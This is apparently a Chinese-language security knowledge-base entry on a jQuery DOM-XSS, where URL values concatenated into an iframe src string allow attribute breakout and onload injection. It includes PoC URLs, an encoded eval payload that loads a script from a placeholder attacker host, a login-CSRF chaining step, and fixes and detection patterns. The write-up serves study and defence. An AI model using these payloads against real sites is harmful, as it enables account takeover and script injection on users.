---
id: web-generic-xss-jquery-iframe-html-string-attr-breakout-dom-xss
title: jQuery HTML 字符串拼 iframe 的 DOM-XSS：URL 可控内容拼入 iframe src 属性，双引号逃逸注入 onload
type: scenario
domain: web
path: web/generic/xss
technique: jquery-iframe-html-string-attribute-escape-dom-xss
tags:
- xss
- dom-xss
- jquery
- iframe
- attribute-breakout
- onload
- source-sink
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1390
  verified_at: '2026-12-19T18:10:04+08:00'
  notes: 已对照原文与截图核对：renderFrame 中 '$("<iframe src=" + url + "" ...)' 拼接、url 拼 hash/param._hash/location.search、path 仅 replace console/ 与 /*、payload "/onload=alert(1)// 与 %22 编码形式、需登录后触发、与登录 CSRF 组合均与原文一致；无来源URL/文章ID/社区名泄漏。原文无受影响版本，未设 affected_versions。dedup 复查：related 为 hash 路由进 jQuery .html() 等其它 jQuery sink，非同一链，保留。
url: /docs/web/generic/xss/web-generic-xss-jquery-iframe-html-string-attr-breakout-dom-xss/
draft: false
kb_aliases:
- renderFrame DOM XSS
- jQuery iframe src 属性逃逸
- iframe HTML 字符串拼接 XSS
- location.search 拼接 iframe
- onload 属性注入
---

# 一句话结论

前端 `renderFrame` 把来自 URL 的 hash/`_hash`/`location.search` 等可控内容拼进 jQuery HTML 字符串 `$('<iframe src="' + url + '" ...></iframe>')`，且只做删 `console/`、删 `/*` 这类无效过滤；攻击者在 URL 中注入双引号即可逃逸 src 属性并追加 `onload=...` 事件，构造 DOM-XSS。该 XSS 需登录后才可触发，可与登录 CSRF 组合放大为打任意用户。

# 原理

- **sink**：jQuery 把 `$('<iframe src="' + url + '" frameborder=0 width="100%" height="99%"></iframe>')` 当作 HTML 字符串交给浏览器 HTML 解析器创建元素。url 中未转义的 `"` 会提前闭合 `src` 属性，其后的文本被解析为新的属性。传入 `"/onload=alert(1)//` 后，iframe 元素带上 `onload` 属性，iframe 一加载即执行 JS。
- **source**：`renderFrame(url, param, path, hash, isOld)` 中的 `url` 依次拼接 `hash`（`#` 后内容，isOld 时以 `/` 拼接）、`param._hash`、`window.location.search`——这些部分可由 URL 控制；`path` 只做了 `path.replace(/(\/?console\/?)/, "")` 与 `path.replace(/\/\*/, "")` 两处删除，不构成安全过滤。
- **为什么成立**：jQuery 解析 HTML 字符串走原生解析器，属性位置允许任意事件属性；`onload` 在 iframe 载入后自动触发，无需用户交互，因此 `"/onload=...` 直接执行。
- **限制**：原文指出该 XSS 必须是用户登录后才能触发（登录后才会进入调用 renderFrame 的页面/路由），所以单靠它只能打已登录且被诱导到构造 URL 的用户；作者因此用登录 CSRF 把它变成可打任意用户的链。
- 原文只给出了函数片段与验证 payload，参数从路由/搜索串到 `url` 的完整解码链未逐行给出（验证 payload 使用 `%22`、`%20` 编码）。

# 触发条件

- 存在把 URL 可控值（hash、`_hash`、query、路径）拼入 jQuery HTML 字符串中 iframe src 的 `renderFrame` 类函数。
- 攻击者可诱导受害者访问构造好的 URL（或经跳转/重定向进入）。
- 受害者已登录（该 XSS 只在登录后可触发）。

# 利用步骤

1. 定位渲染 iframe 的函数：`url` 拼接 `hash`、`param._hash`、`window.location.search`，过滤只删除 `console/` 与 `/*`。
2. 构造验证 payload：`https://<target>/xxx/"/onload=alert(1)//`，确认弹窗。
3. 外带/执行脚本时改用 URL 编码形式：`https://<target>/xxx/%22/onload=%20eval(atob("<base64>"))//`，其中 base64 解码为向 body 追加 `<script src="https://<attacker>/1.js">` 的 JS。
4. 结合登录 CSRF（先用攻击者账号的未使用登录 token 把受害者登进攻击者会话）即可对任意用户触发。

# PoC

```text
https://<target>/xxx/"/onload=alert(1)//
```

```text
https://<target>/xxx/%22/onload=%20eval(atob("BASE64_PAYLOAD"))//
```

`BASE64_PAYLOAD` 解码后类似：

```js
with(document)body.appendChild(createElement('script')).src='https://<attacker>/1.js'
```

# 变体与关联

- 变体：任何把 URL 参数/hash 拼进 `$('<iframe src="' + x + '">')` 或同类 HTML 字符串的代码都是同型 sink，单双引号/尖括号逃逸均可尝试。
- 变体：若只能控制 `location.search`，可用 `?x=%22/onload=...` 形式把引号带进拼接点。
- 关联：[[web-generic-xss-hash-route-param-jquery-html-sink]]（hash 路由参数进 jQuery `.html()` 的 DOM-XSS）、[[web-generic-xss-blacklist-attr-breakout-onmouseover-dom-exfil]]（属性逃逸 + 事件处理器注入）、[[web-generic-oauth-login-csrf-dom-xss-fragment-token-ato]]（本 XSS 与登录 CSRF、fragment token 窃取组合成账号接管链）。

# 检测与防御

- 修复：不要用字符串拼接 HTML 创建 iframe；改用 `document.createElement('iframe')` + `setAttribute`，并对 src 做 URL 白名单与编码。
- 修复：对 `location.search`/`hash` 等 URL 来源数据一律编码后再进入任何 HTML 字符串拼接。
- 加固：CSP `script-src` 不含 `unsafe-inline` 可挡住 `onload=` 内联事件处理器；引入 Trusted Types 可阻断字符串形式 HTML sink。
- 检测：WAF/日志关注 URL 中含 `"/onload=`、`%22/onload=`、`/onload=eval(` 等属性逃逸特征。
